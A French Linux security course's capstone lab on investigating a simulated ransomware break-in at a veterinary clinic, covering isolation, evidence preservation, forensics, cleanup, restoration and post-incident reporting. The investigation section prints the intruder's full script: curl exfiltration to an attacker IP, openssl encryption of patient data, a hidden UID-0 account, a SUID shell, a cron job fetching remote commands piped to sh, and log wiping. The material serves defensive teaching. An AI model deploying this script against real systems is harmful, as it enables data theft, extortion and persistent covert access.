## TP : un vendredi soir

Vendredi, 18 h 40. Votre téléphone sonne. C'est Camille, et sa voix n'est pas la même que d'habitude :

> « Le site de la clinique… il affiche un truc bizarre. Et je n'arrive plus à ouvrir les dossiers des patients. »

Voilà. C'est arrivé. Malgré la porte blindée, malgré le pare-feu, malgré vingt-huit chapitres. Un serveur bien défendu n'est pas un serveur imprenable : c'est un serveur sur lequel on **voit**, on **comprend** et on **répare**. C'est l'examen final.

### Le lab

Pour ce TP, vous n'avez rien à préparer : quelqu'un s'en est chargé pour vous. Importez `labs/29-vendredi-soir.json`. C'est la clinique telle que nous l'avons laissée à la fin du chapitre 28, peu après le passage d'un intrus. Je ne vous dis ni comment il est entré, ni ce qu'il a fait.

::: info
L'horloge du lab reprend là où elle s'est arrêtée : les dates affichées seront celles de l'attaque, pas celles de votre montre. C'est ce que l'on veut pour une enquête.
:::

**Votre mission**, dans cet ordre :

1. constater les dégâts ;
2. empêcher que cela empire ;
3. mettre les preuves à l'abri ;
4. comprendre : par où, quand, qui, quoi ;
5. trouver **tout** ce que l'intrus a laissé derrière lui ;
6. nettoyer, restaurer, rouvrir ;
7. faire en sorte que cela ne se reproduise pas.

Tous les outils nécessaires sont dans les chapitres précédents. Prenez une feuille de papier (vraiment : on ne prend pas de notes sur une machine compromise), notez l'heure de chaque chose que vous découvrez, et essayez **seul** avant de lire la suite. Comptez une bonne heure. Les vrais intervenants, eux, y passent des jours.

::: warning
La tentation sera de redémarrer, d'effacer le fichier bizarre, de « remettre comme avant ». Résistez. Chaque commande impulsive efface une trace, et sans traces vous ne saurez jamais si vous avez *tout* trouvé.
:::

::: question
Vous avez vraiment essayé ?
:::

Alors voici ma solution, pas à pas.

### 1. Constater

```console
root@pc-admin:~# curl -s https://srv-tilleuls
<html><body><h1>VOS DOSSIERS SONT CHEZ NOUS</h1><p>Payez 2 bitcoins avant lundi.</p></body></html>
```

```console
root@srv-tilleuls:~# ls -l /srv/dossiers
total 8
-rw-r--r-- 1 root   veto  42 Dec 23 00:46 acces.log
-rw-rw-r-- 1 julien veto   0 Dec 22 22:45 consultation-moka.txt
-rw-rw---- 1 root   veto 240 Dec 23 02:12 patients.csv.verrouille
```

Une demande de rançon à la place du site, et `patients.csv` remplacé par `patients.csv.verrouille`. C'est un **rançongiciel** : l'attaquant a chiffré les données, il vend la clé. Première note sur la feuille : l'heure du fichier verrouillé. C'est, à la minute près, l'heure du crime.

### 2. Isoler

La première décision n'est pas technique. Faut-il éteindre le serveur ? **Non.** Éteindre, c'est perdre la mémoire vive, les processus en cours, les connexions ouvertes. Il faut couper le **réseau**, pas le courant : débrancher l'intrus sans effacer ses pas. Le plus propre est de le faire sur le routeur, une machine qui, elle, n'est pas compromise :

```ios
R-TILLEULS#enable
R-TILLEULS#configure terminal
Enter configuration commands, one per line.  End with CNTL/Z.
R-TILLEULS(config)#interface GigabitEthernet0/2
R-TILLEULS(config-if)#shutdown
*Dec 23 02:12:45.864: %LINK-5-CHANGED: Interface GigabitEthernet0/2, changed state to administratively down
*Dec 23 02:12:45.864: %LINEPROTO-5-UPDOWN: Line protocol on Interface GigabitEthernet0/2, changed state to down
R-TILLEULS(config-if)#end
*Dec 23 02:12:45.864: %SYS-5-CONFIG_I: Configured from console by console
R-TILLEULS#show ip interface brief | include 0/2
GigabitEthernet0/2         203.0.113.1     YES manual administratively down down
```

```console
root@srv-tilleuls:~# ping -c 1 -W 2 203.0.113.66
PING 203.0.113.66 (203.0.113.66) 56(84) bytes of data.
From 192.168.20.1 icmp_seq=1 Destination Net Unreachable

--- 203.0.113.66 ping statistics ---
1 packets transmitted, 0 received, +1 errors, 100% packet loss, time 0ms
```

L'interface vers Internet est `administratively down`. Si un programme caché devait envoyer des données ou recevoir des ordres, il parle désormais dans le vide. La clinique est coupée du monde, et c'est exactement ce que nous voulons.

### 3. Mettre les preuves à l'abri

Avant de toucher à quoi que ce soit, on photographie la scène :

```console
root@srv-tilleuls:~# mkdir -m 700 /root/incident
root@srv-tilleuls:~# cd /root/incident
root@srv-tilleuls:~/incident# date > photo.txt
root@srv-tilleuls:~/incident# who >> photo.txt
root@srv-tilleuls:~/incident# ss -tnp >> photo.txt
root@srv-tilleuls:~/incident# ps aux >> photo.txt
root@srv-tilleuls:~/incident# cp -a /var/log /srv/dossiers /etc/passwd /etc/cron.d /var/tmp .
root@srv-tilleuls:~/incident# cd
root@srv-tilleuls:~# tar czf incident.tgz incident
root@srv-tilleuls:~# sha256sum incident.tgz
d26092ab09c3a9880ed220e657846885c861bb62770e5b75ffd18a7b589d11ae  incident.tgz
```

La date, qui est connecté, les connexions, les processus, puis une copie complète des journaux et des fichiers suspects. L'option `-a` de `cp` conserve les dates et les propriétaires : sans elle, toutes les traces auraient l'heure de *votre* passage. L'empreinte, enfin, prouvera plus tard que l'archive n'a pas changé : recopiez-la sur la feuille de papier.

Et une preuve ne reste pas chez la victime. Par chance, nous avons une fente, au chapitre précédent :

```console
root@srv-tilleuls:~# ssh -i /root/.ssh/sauvegarde depot@192.168.20.20 < incident.tgz
Pseudo-terminal will not be allocated because stdin is not a terminal.
recu : 2026-12-23_02-12-46.8tTEFr.tar, 1227025 octets
```

La sauvegarde automatique vient de servir de coffre à scellés.

### 4. Comprendre

Commençons par le lieu du crime :

```console
root@srv-tilleuls:~# grep -c -E "julien|camille" /var/log/auth.log
0
root@srv-tilleuls:~# systemctl is-active auditd
inactive
```

Zéro ligne mentionnant `julien` ou `camille` dans `auth.log`, alors qu'ils se connectent tous les jours. Et `auditd`, la boîte noire, est arrêté. Ce silence est un aveu : quelqu'un a fait le ménage, et il avait les pouvoirs de `root` pour le faire. Ce que raconte cette machine ne vaut plus rien.

Mais il existe une copie, dans un endroit que l'intrus ne pouvait pas atteindre :

```console
root@srv-sauvegarde:~/restauration# cd /var/log/distant/srv-tilleuls
root@srv-sauvegarde:/var/log/distant/srv-tilleuls# grep "(to " su.log
Dec 23 02:12:40 srv-tilleuls su[290]: (to camille) julien on pts/0
root@srv-sauvegarde:/var/log/distant/srv-tilleuls# grep COMMAND sudo.log | tail -n 1
Dec 23 02:12:40 srv-tilleuls sudo:  camille : PWD=/home/camille ; USER=root ; COMMAND=/usr/bin/bash /var/tmp/.maj.sh
root@srv-sauvegarde:/var/log/distant/srv-tilleuls# grep Accepted sshd.log | tail -n 3
Dec 23 01:51:40 srv-tilleuls sshd[280]: Accepted publickey for julien from 192.168.10.20 port 49159 ssh2: ED25519 SHA256:EcqCKGKGevYHXKzEpr/rCGEu5L0WU3awNfvqVA04nCQ
Dec 23 01:52:40 srv-tilleuls sshd[283]: Accepted publickey for julien from 192.168.10.20 port 49160 ssh2: ED25519 SHA256:EcqCKGKGevYHXKzEpr/rCGEu5L0WU3awNfvqVA04nCQ
Dec 23 02:12:40 srv-tilleuls sshd[286]: Accepted publickey for julien from 192.168.10.20 port 49161 ssh2: ED25519 SHA256:EcqCKGKGevYHXKzEpr/rCGEu5L0WU3awNfvqVA04nCQ
root@srv-sauvegarde:/var/log/distant/srv-tilleuls# cd
```

Tout est là. On lit les trois extraits de bas en haut, comme un roman policier :

- `Accepted publickey for julien from 192.168.10.20` : trois connexions avec la clé de **Julien**, depuis `PC-ACCUEIL`, le poste de l'accueil. Pas d'Internet, pas de force brute : l'intrus était **dans la clinique** ;
- `su: (to camille) julien on pts/0` : à peine entré, « Julien » est devenu Camille. Il connaissait donc son mot de passe ;
- `sudo: camille … COMMAND=/usr/bin/bash /var/tmp/.maj.sh` : devenu Camille, il a lancé avec `sudo` un script au nom de mise à jour, caché par un point.

::: question
La dernière ligne accuse Camille. Comment prouver que ce n'était pas elle ?
:::

Regardez la ligne suivante du même journal :

```console
root@srv-sauvegarde:~# grep "session opened for user root" /var/log/distant/srv-tilleuls/sudo.log | tail -n 1
Dec 23 02:12:40 srv-tilleuls sudo: pam_unix(sudo:session): session opened for user root(uid=0) by julien(uid=1000)
```

`by julien(uid=1000)`. Le numéro est celui de Camille, mais le nom est celui de la personne connectée au terminal. Et nous avons mieux : la boîte noire. L'intrus l'a arrêtée, mais **après** l'avoir laissée enregistrer tout ce qui précédait. Il a aussi voulu effacer ses règles ; notre verrou `-e 2` a refusé. L'option `-ul` de `ausearch` cherche par `auid`, le bracelet posé à l'entrée, celui qui ne change jamais :

```console
root@srv-tilleuls:~# ausearch -k racine -ul julien -i | grep -o "proctitle=.*" | tail -n 9
proctitle=su - camille -c sudo -S bash /var/tmp/.maj.sh
proctitle=sudo bash /var/tmp/.maj.sh
proctitle=bash /var/tmp/.maj.sh
proctitle=curl -s -m 5 -T /srv/dossiers/patients.csv http://203.0.113.66:8080/
proctitle=openssl enc -aes-256-cbc -pbkdf2 -k 257841909228788 -in /srv/dossiers/patients.csv -out /srv/dossiers/patients.csv.verrouille
proctitle=rm /srv/dossiers/patients.csv
proctitle=useradd -o -u 0 -g 0 -M -d /root -s /bin/bash -c maintenance support
proctitle=install -m 4755 /bin/bash /usr/local/bin/.maj
proctitle=systemctl stop auditd
```

Neuf lignes, et l'histoire entière. En français :

| Ce qu'il a tapé | Ce que cela veut dire |
|-----------------|-----------------------|
| `su - camille`, `sudo bash` | il prend l'identité de Camille, puis les pouvoirs de `root` |
| `curl -T patients.csv http://203.0.113.66` | il **envoie** les dossiers à `PC-PIRATE` |
| `openssl enc …` puis `rm` | il chiffre le fichier et efface l'original |
| `useradd -o -u 0 … support` | il se crée un second `root` |
| `install -m 4755 /bin/bash` | il se fabrique une clé passe-partout |
| `systemctl stop auditd` | il éteint la caméra, et la caméra le filme pendant qu'il le fait |

Deuxième ligne du tableau : les dossiers sont **sortis**. Aucune sauvegarde ne répare cela. C'est la découverte la plus grave de l'enquête, et nous y reviendrons.

L'intrus a oublié son script derrière lui, ce qui arrive plus souvent qu'on ne le croit :

```console
root@srv-tilleuls:~# cat /var/tmp/.maj.sh
#!/bin/bash
curl -s -m 5 -T /srv/dossiers/patients.csv http://203.0.113.66:8080/
openssl enc -aes-256-cbc -pbkdf2 -k $RANDOM$RANDOM$RANDOM -in /srv/dossiers/patients.csv -out /srv/dossiers/patients.csv.verrouille
rm /srv/dossiers/patients.csv
echo "<html><body><h1>VOS DOSSIERS SONT CHEZ NOUS</h1><p>Payez 2 bitcoins avant lundi.</p></body></html>" > /var/www/site/index.html
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash -c maintenance support
install -m 4755 /bin/bash /usr/local/bin/.maj
echo "*/10 * * * * root curl -s -m 5 http://203.0.113.66:8080/ordres | sh" > /etc/cron.d/maj-systeme
systemctl stop auditd
auditctl -D
ssh -i /root/.ssh/sauvegarde depot@192.168.20.20 "rm -rf /srv/depots" < /dev/null
sed -i -e /julien/d -e /camille/d -e /support/d /var/log/auth.log
```

Trois lignes nous avaient échappé, parce qu'elles venaient après l'arrêt de la boîte noire ou parce qu'une redirection n'est pas un programme : une tâche `cron`, une tentative d'effacer nos sauvegardes, et le nettoyage d'`auth.log`. La réponse du coffre à `rm -rf /srv/depots` ? « rien recu ». La fente a tenu.

### 5. Trouver tout ce qu'il a laissé

Le script nous dit où chercher, mais ne lui faites pas confiance : il est peut-être passé plusieurs fois. On cherche **par nature**, avec les méthodes des chapitres 5 et 23.

Des comptes tout-puissants :

```console
root@srv-tilleuls:~# awk -F: '$3 == 0 {print $1, $6, $7}' /etc/passwd
root /root /bin/bash
support /root /bin/bash
```

`support` a le numéro 0. Pour Linux, il **est** `root` : c'est le numéro qui compte, pas le nom.

Des programmes SUID apparus récemment :

```console
root@srv-tilleuls:~# find / -xdev -type f -perm -4000 -newer /usr/local/sbin/sauvegarde -ls
     5474      4 -rwsr-xr-x   1 root     root           31 Dec 23 02:12 /usr/local/bin/.maj
root@srv-tilleuls:~# ls -l /bin/bash
-rwxr-xr-x 1 root root 31 Dec 22 22:45 /bin/bash
```

`/usr/local/bin/.maj` : un nom qui commence par un point, dans un dossier où personne ne regarde, la même taille que `/bin/bash`, et le bit SUID. N'importe quel compte qui l'exécute devient `root`. C'est la clé passe-partout.

Et, plus largement, tout ce qui a changé depuis le chapitre 28 :

```console
root@srv-tilleuls:~# find /etc /usr /home /root/.ssh /var/www /var/tmp -type f -newer /usr/local/sbin/sauvegarde
/etc/cron.d/sauvegarde
/etc/cron.d/maj-systeme
/etc/passwd
/etc/shadow
/etc/group
/etc/gshadow
/etc/subuid
/etc/subgid
/etc/passwd-
/etc/shadow-
/etc/group-
/etc/gshadow-
/usr/local/bin/.maj
/var/www/site/index.html
/var/tmp/.maj.sh
root@srv-tilleuls:~# cat /etc/cron.d/maj-systeme
*/10 * * * * root curl -s -m 5 http://203.0.113.66:8080/ordres | sh
```

La tâche `maj-systeme` irait chercher des ordres sur la machine du pirate toutes les dix minutes, et les exécuterait en `root`. Sans elle, vous nettoyez le vendredi, et il revient le samedi.

Reste une question désagréable : peut-on encore croire ce que répondent `ls`, `find` et les autres ? L'intrus a été `root`, il a pu les remplacer. Nous avons appris au chapitre 23 à poser la question à `dpkg -V`. Rangeons sa réponse dans le dossier de l'enquête, puis séparons les fichiers de configuration (ceux marqués `c`) du reste :

```console
root@srv-tilleuls:~# dpkg -V > /root/incident/dpkg.txt
root@srv-tilleuls:~# grep -c ' c ' /root/incident/dpkg.txt
7
root@srv-tilleuls:~# grep -v ' c ' /root/incident/dpkg.txt
root@srv-tilleuls:~# echo "code de retour : $?"
code de retour : 1
root@srv-tilleuls:~# dpkg -S /usr/local/bin/.maj
dpkg-query: no path found matching pattern /usr/local/bin/.maj
```

La première commande `grep` compte les fichiers de configuration modifiés : ce sont les nôtres, réglés au fil des chapitres (relisez tout de même la liste). La seconde cherche tout le reste, et ne trouve rien : c'est ce que signifie le code de retour 1. Aucun programme installé par un paquet n'a été touché. Quant à `.maj`, aucun paquet ne le connaît, ce qui confirme que c'est un intrus.

Gardez en tête la limite du chapitre 23 : ces empreintes sont rangées sur la machine compromise. C'est un indice rassurant, pas une preuve.

### 6. Nettoyer

```console
root@srv-tilleuls:~# rm /etc/cron.d/maj-systeme /usr/local/bin/.maj /var/tmp/.maj.sh
root@srv-tilleuls:~# userdel support
userdel: user support is currently used by process 1
root@srv-tilleuls:~# sed -i '/^support:/d' /etc/passwd /etc/shadow
root@srv-tilleuls:~# pwck -r | grep -i support
root@srv-tilleuls:~# awk -F: '$3 == 0 {print $1}' /etc/passwd
root
```

`userdel` a refusé : il croit que `support` est utilisé par le processus 1, parce qu'il compare les numéros, et que le processus 1 appartient au numéro 0. L'intrus le savait peut-être. On retire donc la ligne à la main dans les deux fichiers, et `awk` confirme qu'il n'y a plus qu'un seul `root`.

::: error
Dans la vraie vie, après une compromission `root`, la seule réponse vraiment sûre est de **réinstaller** le serveur et de restaurer les données. Un intrus sérieux peut modifier le noyau lui-même, et vos outils vous mentiront. Nous nettoyons ici pour apprendre, et parce que la boîte noire nous a donné la liste complète. Sans cette liste, on réinstalle.
:::

Les secrets connus de l'intrus ne valent plus rien : le mot de passe de Camille, et la clé de Julien.

```console
root@srv-tilleuls:~# echo 'camille:Trois-Hiboux-Sous-La-Neige' | chpasswd
root@srv-tilleuls:~# echo 'julien:Vieux-Tracteur-Bleu-Du-Sud' | chpasswd
root@srv-tilleuls:~# > /home/julien/.ssh/authorized_keys
root@srv-tilleuls:~# passwd -S camille
camille P 12/23/2026 0 99999 7 -1
root@srv-tilleuls:~# ls -l /home/julien/.ssh/authorized_keys
-rw------- 1 julien julien 0 Dec 23 02:12 /home/julien/.ssh/authorized_keys
```

Reste la faille elle-même. Elle n'est pas dans SSH ni dans le pare-feu. Elle est dans une commande que nous avions laissée ouverte à tous : `su`. Pourquoi Julien aurait-il besoin de devenir Camille ? PAM a une règle prête pour cela, écrite en commentaire dans le fichier depuis l'installation :

```console
root@srv-tilleuls:~# sed -i 's/^# auth       required   pam_wheel.so$/auth       required   pam_wheel.so use_uid group=sudo/' /etc/pam.d/su
root@srv-tilleuls:~# grep pam_wheel /etc/pam.d/su | head -n 2
auth       required   pam_wheel.so use_uid group=sudo
# auth       sufficient pam_wheel.so trust
```

`pam_wheel` n'accepte dans `su` que les membres d'un groupe, ici `sudo`. Vérifions en jouant l'intrus, avec le **bon** mot de passe :

```console
julien@srv-tilleuls:~$ echo 'Trois-Hiboux-Sous-La-Neige' | su - camille -c id
su: Permission denied
```

Même en connaissant le secret, la porte ne s'ouvre plus. Et l'on rallume la caméra :

```console
root@srv-tilleuls:~# systemctl start auditd
root@srv-tilleuls:~# systemctl is-active auditd
active
root@srv-tilleuls:~# auditctl -s | head -n 1
enabled 2
```

### 7. Restaurer

Le chemin est celui du chapitre 28. Un seul piège : quelle archive choisir ? Pas la dernière ! Ce sont nos scellés. Il nous faut la dernière sauvegarde **d'avant** l'heure notée sur la feuille :

```console
root@srv-sauvegarde:~# ls -l /srv/depots
total 2076
-rw------- 1 depot depot  446825 Dec 23 00:50 2026-12-23_00-50-39.D9iYs9.tar
-rw------- 1 depot depot  446440 Dec 23 00:51 2026-12-23_00-51-40.dAorYg.tar
-rw------- 1 depot depot 1227025 Dec 23 02:12 2026-12-23_02-12-46.8tTEFr.tar
root@srv-sauvegarde:~# mkdir -m 700 /root/restauration
root@srv-sauvegarde:~# cd /root/restauration
root@srv-sauvegarde:~/restauration# tar xf "$(ls /srv/depots/*.tar | tail -n 2 | head -n 1)"
root@srv-sauvegarde:~/restauration# openssl dgst -sha256 -verify /home/depot/tilleuls.pub -signature dossiers.sig dossiers.tgz.enc
Verified OK
root@srv-sauvegarde:~/restauration# openssl pkeyutl -decrypt -inkey /root/clinique.key -in session.key.enc -out session.key
root@srv-sauvegarde:~/restauration# openssl enc -d -aes-256-cbc -pbkdf2 -pass file:session.key -in dossiers.tgz.enc -out dossiers.tgz
root@srv-sauvegarde:~/restauration# install -m 600 -o depot -g depot dossiers.tgz /home/depot/
root@srv-sauvegarde:~/restauration# cd
root@srv-sauvegarde:~# rm -r /root/restauration
root@srv-sauvegarde:~# tar tzf /home/depot/dossiers.tgz | grep -E "patients|index.html"
srv/dossiers/patients.csv
var/www/site/index.html
```

```console
user@pc-admin:~/ac$ scp depot@192.168.20.20:dossiers.tgz .
dossiers.tgz                            100% 120091     117.3KB/s   00:00
```

```console
user@pc-admin:~/ac$ scp dossiers.tgz camille@srv-tilleuls:
Clinique veterinaire des Tilleuls : acces reserve au personnel.
Toute connexion est journalisee. Un acces non autorise est un delit
(article 323-1 du Code penal).
dossiers.tgz                            100% 120091     117.3KB/s   00:00
user@pc-admin:~/ac$ rm dossiers.tgz
```

```console
root@srv-tilleuls:~# rm /srv/dossiers/patients.csv.verrouille
root@srv-tilleuls:~# tar xzf /home/camille/dossiers.tgz -C / srv/dossiers/patients.csv var/www/site
root@srv-tilleuls:~# shred -u /home/camille/dossiers.tgz
root@srv-tilleuls:~# cd /srv/dossiers
root@srv-tilleuls:/srv/dossiers# sha256sum -c /root/empreintes.txt
patients.csv: OK
root@srv-tilleuls:/srv/dossiers# ls -l patients.csv
-rw-rw---- 1 root veto 216 Dec 23 00:46 patients.csv
root@srv-tilleuls:/srv/dossiers# cd
```

`patients.csv: OK`. Les dossiers sont revenus, et le site avec eux.

### Et sans sauvegarde ?

Une curiosité, avant de rouvrir. Relisez la ligne `openssl enc` de la boîte noire. L'intrus a tiré un mot de passe au hasard, `$RANDOM$RANDOM$RANDOM`, pour que personne ne le connaisse. Mais le noyau, lui, a vu passer la commande **avec** sa valeur :

```console
root@srv-tilleuls:~# ausearch -k racine -ul julien -i | grep -oE 'enc .* -k [0-9]+' | grep -oE '[0-9]+$'
257841909228788
```

```console
root@srv-tilleuls:~# openssl enc -d -aes-256-cbc -pbkdf2 -k 257841909228788 -in /root/incident/dossiers/patients.csv.verrouille | head -n 2
id;animal;espece;proprietaire;telephone;dernier_soin
1;Moka;chat;Louise Bernard;06 12 34 56 78;vaccin rage
```

Moka est de retour, sans payer un centime. Ne comptez pas là-dessus : les vrais rançongiciels sont mieux écrits. Mais il existe des outils gratuits qui ouvrent les fichiers des plus maladroits d'entre eux (le site *No More Ransom* les rassemble). C'est une raison de plus de garder les fichiers verrouillés dans les scellés, et de ne pas payer dans la panique : payer finance l'attaque suivante, et ne garantit rien.

### 8. Surveiller, puis rouvrir

Un intrus revient souvent dans les jours qui suivent. Posons deux sentinelles là où il est passé :

```console
root@srv-tilleuls:~# cat > /etc/cron.d/sentinelle <<'FIN'
*/15 * * * * root awk -F: '$3 == 0 && $1 != "root"' /etc/passwd | grep -q . && logger -p auth.crit "Un second compte UID 0 existe"
*/15 * * * * root cd /var/www/site && sha256sum --quiet -c /root/site.sha256 || logger -p auth.crit "Le site a change"
FIN
root@srv-tilleuls:~# cd /var/www/site
root@srv-tilleuls:/var/www/site# sha256sum index.html > /root/site.sha256
root@srv-tilleuls:/var/www/site# sha256sum -c /root/site.sha256
index.html: OK
root@srv-tilleuls:/var/www/site# cd
```

Tous les quarts d'heure : y a-t-il un second compte numéro 0 ? La page d'accueil a-t-elle changé ? Si oui, une ligne critique part dans les journaux, donc dans le coffre. Alors seulement, on rebranche Internet :

```ios
R-TILLEULS#enable
R-TILLEULS#configure terminal
Enter configuration commands, one per line.  End with CNTL/Z.
R-TILLEULS(config)#interface GigabitEthernet0/2
R-TILLEULS(config-if)#no shutdown
*Dec 23 02:12:51.269: %LINK-3-UPDOWN: Interface GigabitEthernet0/2, changed state to up
*Dec 23 02:12:51.269: %LINEPROTO-5-UPDOWN: Line protocol on Interface GigabitEthernet0/2, changed state to up
R-TILLEULS(config-if)#end
*Dec 23 02:12:51.269: %SYS-5-CONFIG_I: Configured from console by console
R-TILLEULS#show ip interface brief | include 0/2
GigabitEthernet0/2         203.0.113.1     YES manual up                    up
```

```console
root@pc-pirate:~# curl -sk https://192.168.20.10
<html><body><h1>Clinique veterinaire des Tilleuls - dossiers des patients</h1></body></html>
```

```console
root@srv-tilleuls:~# sauvegarde
recu : 2026-12-23_02-12-51.EnVcUM.tar, 449108 octets
root@srv-tilleuls:~# rapport-securite | head -n 4
Rapport de srv-tilleuls, le 23/12/2026 a 02:12
--- Connexions SSH acceptees
--- Comptes inconnus essayes en SSH, par adresse
--- sudo refuses
root@srv-tilleuls:~# systemctl is-active ssh nginx auditd fail2ban
active
active
active
active
```

Une sauvegarde toute fraîche, quatre services debout. La clinique est ouverte.

### Le lendemain

Le travail technique est fini. L'autre commence.

**Prévenir.** Des données personnelles ont été volées : des noms, des téléphones. En Europe, la loi (le RGPD) impose de le déclarer à l'autorité compétente, la CNIL en France, dans les **72 heures**, et de prévenir les personnes si le risque est élevé. On porte plainte : l'archive scellée et son empreinte sont là pour cela. Le mensonge par omission coûte toujours plus cher que l'incident.

**Comprendre sans accuser.** Julien avait laissé sa session ouverte pour aller promener un chien. Camille tapait son mot de passe devant la salle d'attente. Ce ne sont pas des coupables, ce sont des **causes**, et elles se corrigent : l'écran de l'accueil se verrouille désormais tout seul au bout de trois minutes, et Camille se sert d'un gestionnaire de mots de passe. Si vous cherchez un coupable, la prochaine fois, personne ne vous appellera.

**Écrire.** Une page, pas plus : la chronologie, ce qui a marché, ce qui a manqué, ce que l'on change, qui le fait, et pour quand. Voici celle de la clinique :

| Ce qui a tenu | Ce qui a cédé |
|---------------|---------------|
| le pare-feu : rien n'est entré par Internet | un poste resté ouvert à l'accueil |
| le coffre à journaux, intact | un mot de passe tapé devant témoins |
| le verrou `-e 2` de la boîte noire | `su` ouvert à tous les comptes |
| la fente des sauvegardes | aucun contrôle sur ce qui **sort** du serveur |

La dernière case est un devoir de vacances : notre pare-feu filtre ce qui entre, et laisse tout sortir. Avec une règle qui n'autorise `SRV-TILLEULS` à parler vers l'extérieur que pour ses mises à jour, `curl` n'aurait rien pu envoyer. Vous savez le faire : `ufw default deny outgoing`, puis les exceptions, une par une. Essayez, le lab est là pour être cassé.

### Pour finir

Regardez le chemin. Au chapitre 1, une commande suffisait pour lire les dossiers des patients depuis l'autre bout du monde. Aujourd'hui, il a fallu être assis dans la salle d'attente, et connaître un mot de passe. L'attaque a duré une minute, vous l'avez reconstituée entièrement, et la clinique a rouvert le soir même.

La sécurité n'est pas un état que l'on atteint : c'est une habitude. Un serveur se met à jour, se relit, se surveille, se restaure pour de faux avant de l'être pour de vrai. Vous avez maintenant les réflexes, et surtout la méthode : **observer, comprendre, fermer, vérifier**. Elle marche pour les outils de ce cours comme pour ceux qui n'existent pas encore.

Bonne route. Et verrouillez votre écran.

::: summary
- Dans l'ordre : constater, **isoler** (le réseau, pas le courant), **préserver**, comprendre, nettoyer, restaurer, rouvrir, raconter.
- Le journal de la machine compromise ne vaut rien ; sa copie dans le coffre vaut de l'or.
- `ausearch -ul nom` suit une personne à travers `su` et `sudo` : l'`auid` ne ment pas.
- Chercher les portes dérobées par nature : comptes UID 0, fichiers SUID récents, tâches `cron`, clés SSH, fichiers modifiés depuis une date sûre.
- Après une compromission `root`, réinstaller est la règle ; nettoyer est l'exception.
- Restaurer une archive **antérieure** à l'attaque, et changer tous les secrets.
- `pam_wheel` réserve `su` à un groupe.
- Données volées : déclaration sous 72 heures, et un compte rendu sans coupable.
:::
